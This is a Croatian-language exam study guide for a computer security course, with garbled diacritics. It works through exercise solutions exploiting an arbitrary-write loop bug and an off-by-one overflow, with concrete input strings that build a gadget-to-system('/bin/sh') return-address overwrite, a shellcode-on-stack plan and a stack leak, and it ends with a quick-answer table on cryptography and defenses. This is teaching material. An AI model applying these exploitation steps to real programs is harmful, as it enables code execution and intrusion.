**b) Petlja se izvede 5 puta umjesto 2:**

Varijabla `i` je na adresi dbac = seq[7]. Ako postavimo `i` na negativnu vrijednost (ili malu vrijednost), petlja se nastavlja!

Ulaz: `7 0 7 0` â€” svaki put postavi seq[7] = i = 0, pa se petlja resetira. Ali to je beskonaÄna petlja...

Bolje: prvi unos postavi i na 0 ili neku malu vrijednost. Npr:
```
7 fffffffd 0 baba
```
Ovo postavlja seq[7] (= i) na 0xfffffffd = -3 (signed int). Petlja: for(i=-3; i<2; ...) â†’ 5 iteracija (-3, -2, -1, 0, 1).

Ali pazi â€” ovo se izvrÅ¡ava u PRVOJ iteraciji! U drugoj iteraciji i je opet 1 (jer je i++ veÄ‡ izvrÅ¡en). Treba razmisliti o redoslijedu...

Zapravo: u prvoj iteraciji (i=0): scanf Äita index=7, value=0xfffffffe â†’ seq[7] = i = 0xfffffffe = -2. Na kraju iteracije: i++ â†’ i=-1. Provjera: -1<2 â†’ da, nastavlja. Sad imamo 2. iteraciju (i=-1): normalan unos. i++ â†’ i=0. 3. iteracija (i=0), 4. iteracija (i=1). Ukupno: 4 iteracije (0, -1, 0, 1) â€” to je 4 a ne 5.

Za 5 iteracija: postavi i na -3 â†’ ali i++ se prvo izvrÅ¡i â†’ i = -3+1 = -2. Zatim -2<2 â†’ da. Iteracije: i=0 (postavi na -3), zatim i=-2, -1, 0, 1. To je 5 ukupno!

Ulaz: `7 fffffffd 0 0` (prva iteracija: index=7 value=0xfffffffd postavi i=-3, druga iteracija poÄinje s i=-2)

**c) Gadget napad (gadget na 0x555555557fd0 koji postavlja rdi na "/bin/sh" i radi ret):**

Trebamo: RET â†’ gadget â†’ system()

Dva koraka za RET adresu:
1. seq[10] = donji 4 bajta gadgeta = 0x55557fd0
2. seq[11] = gornji 4 bajta gadgeta = 0x00005555

Ali i adresa system() mora biti na stogu nakon gadgeta (jer gadget zavrÅ¡ava s ret).

RET+8 je na adresi dbc0 â†’ seq[12] i seq[13].

Problem: petlja ide samo 2 puta, a trebamo 4 upisa (seq[10], seq[11], seq[12], seq[13]).

RjeÅ¡enje: u prvom prolazu postavimo i na malu vrijednost da dobijemo viÅ¡e iteracija, a u ostalim prolazima piÅ¡emo adrese.

Ulaz:
```
7 fffffffc 10 55557fd0
```
Iteracija 0: i=0, postavi seq[7]=i=0xfffffffc=-4, i++ â†’ i=-3
Iteracija 1: i=-3, postavi seq[10]=0x55557fd0, i++ â†’ i=-2
Sad treba nastaviti...
```
11 5555 12 f7c58750
```
Iteracija 2: i=-2, postavi seq[11]=0x00005555, i++ â†’ i=-1
Iteracija 3: i=-1, postavi seq[12]=0xf7c58750, i++ â†’ i=0

Trebamo i seq[13]=0x00007fff:
```
13 7fff 0 0
```
Iteracija 4: i=0, postavi seq[13]=0x00007fff, i++ â†’ i=1
Iteracija 5: i=1, postavi seq[0]=0 (nebitno), i++ â†’ i=2, 2<2 false â†’ kraj

Ukupni ulaz: `7 fffffffc 10 55557fd0 11 5555 12 f7c58750 13 7fff 0 0`

Stog:
```
dbb8: 0x0000555555557fd0  â† RET = adresa gadgeta (pop rdi; ...; ret)
dbc0: 0x00007ffff7c58750  â† gadget radi ret â†’ skoÄi na system()
```

Hmm, zapravo gadget radi pop rdi koji Äita s vrha stoga, pa moramo staviti adresu "/bin/sh" za pop rdi. Ali zadatak kaÅ¾e da gadget SAM postavlja rdi na "/bin/sh" i zavrÅ¡ava s ret â€” dakle ne treba staviti "/bin/sh" na stog. Samo treba:

```
dbb8: adresa gadgeta (postavi rdi="/bin/sh", ret)
dbc0: adresa system()
```

Dakle trebamo 4 upisa: seq[10], seq[11], seq[12], seq[13]. To je 4 iteracije za same adrese + 1 za promjenu i = 5+1 iteracija minimalno.

Ulaz: `7 fffffffc 10 55557fd0 11 5555 12 f7c58750 13 7fff 0 0`

**d) Shellcode napad (bez W^X):**

Bez W^X, stog je IZVRÅ IV. NapadaÄ moÅ¾e:
1. Pisati shellcode na stog (u seq niz)
2. Postaviti RET adresu na poÄetak shellcode-a (= adresa seq = 0x7fffffffdb90)

Shellcode je 64 bajta = 16 int-ova. NapadaÄ mora:
1. ProÅ¡iriti petlju (postaviti i na malu vrijednost)
2. Upisati shellcode u seq[0] do seq[15] (64 bajta)
3. Upisati adresu db90 u seq[10] i seq[11]

**e) Kako zakljuÄiti da nema kanarinca?**
Iz stoga vidimo da NEMA kanarinÄeve vrijednosti izmeÄ‘u lokalnih varijabli i starog RBP/RET adrese. Da su kanarinci ukljuÄeni, vidjeli bismo dodatnu vrijednost na stogu.

**f) Bi li kanarinac sprijeÄio napad iz d)?**
**NE nuÅ¾no!** Jer napadaÄ koristi `seq[index] = value` koji piÅ¡e na PROIZVOLJNU lokaciju. NapadaÄ moÅ¾e PRESKOÄŒITI kanarinac â€” piÅ¡e direktno na RET adresu bez da dira kanarinac! (seq[10] = RET adresa, bez diranja seq[8] i seq[9] gdje bi bio kanarinac). Dakle, napad je moguÄ‡ i s kanarincima!

### Zadatak 4 (VjeÅ¾be 2021 â€” procitaj_niz, off-by-one)

**Kod:**
```c
void procitaj_niz() {
    int i;
    int n;
    int niz[10];
    printf("Upisite broj elemenata niza: ");
    scanf("%d", &n);
    if (n > 10) { printf("Previse!"); return; }
    for (i=0; i<=n; i++)     // â† BUG: <= umjesto <
        scanf("%d", &niz[i]);
    for (i=0; i<=n; i++)
        printf("%d\n", niz[i]);
}
```

**Off-by-one greÅ¡ka:** `i<=n` umjesto `i<n` â†’ piÅ¡e JEDAN element viÅ¡e nego Å¡to niz moÅ¾e primiti!

Ako n=10: petlja ide 0,1,...,10 = 11 elemenata, ali niz ima samo 10 mjesta (niz[0] do niz[9]).
niz[10] piÅ¡e IZVAN niza â†’ prepisuje `n` (jer n je na viÅ¡oj adresi od niz, deklariran ranije).

**a) Napad s W^X i ASLR (Äitanje memorije stoga):**
Postavimo n=10, zatim za niz[10] upiÅ¡emo VELIKU vrijednost za n (npr. 100000). Sad je n=100000. SljedeÄ‡a petlja (ispis) radi `for(i=0; i<=100000; i++) printf(niz[i])` â†’ ispisuje SVE sa stoga, ukljuÄujuÄ‡i adrese za povratak, stare RBP-ove itd. â€” curenje memorije!

**b) Napad bez W^X i ASLR (izvrÅ¡enje koda):**
Koristimo istu off-by-one greÅ¡ku da prepiÅ¡emo n na veliku vrijednost, zatim piÅ¡emo dalje po stogu (shellcode + adresa za povratak).

**c) Obrana kanarincima:**
Kanarinac detektira linearan overflow â€” napadaÄ mora prepisati kanarinac da bi doÅ¡ao do RET adrese. Ako se kanarinac promijeni â†’ program se prekida.

---

# SAÅ½ETAK â€” NajÄeÅ¡Ä‡a pitanja i brzi odgovori

| Pitanje | Odgovor |
|---------|---------|
| Tri sigurnosna zahtjeva? | Povjerljivost, integritet, raspoloÅ¾ivost |
| AES pruÅ¾a integritet? | **NE** |
| AES pruÅ¾a savrÅ¡enu povjerljivost? | **NE** |
| Jednokratna biljeÅ¾nica pruÅ¾a? | Samo savrÅ¡enu povjerljivost |
| Kerckhoffsov princip? | Sigurnost ovisi o kljuÄu, NE o tajnosti algoritma |
| Fail securely? | Kod pada â†’ pretpostavi NESIGURAN ishod |
| RSA enkripcija formula? | c = m^e mod N |
| RSA potpis formula? | s = (P(H(m)))^d mod N |
| Digitalna omotnica? | AES za poruku + RSA za kljuÄ |
| HMAC vs SHA256? | HMAC koristi kljuÄ â†’ pruÅ¾a integritet; SHA256 ne |
| HTTPOnly kolaÄiÄ‡? | SprjeÄava JS pristup (ne HTTPS â€” to je Secure flag) |
| W^X zaÅ¡tita? | Stog nije izvrÅ¡iv â†’ shellcode na stogu ne radi |
| Kanarinci? | Detektiraju linearni overflow, ALI ne arbitrary write |
| CBC napad na kolaÄiÄ‡? | Modificiraj IV: iv' = iv XOR stari_tekst XOR novi_tekst |
| CTR napad na kolaÄiÄ‡? | c' = c XOR stari_tekst XOR novi_tekst |
| SQL injection obrana? | Prepared statements (pripremljene izjave) |
| Tko potpisuje certifikat? | PRIVATNI kljuÄ IZDAVAÄŒA (CA) |

---

**Sretno na ispitu! ðŸŽ“**
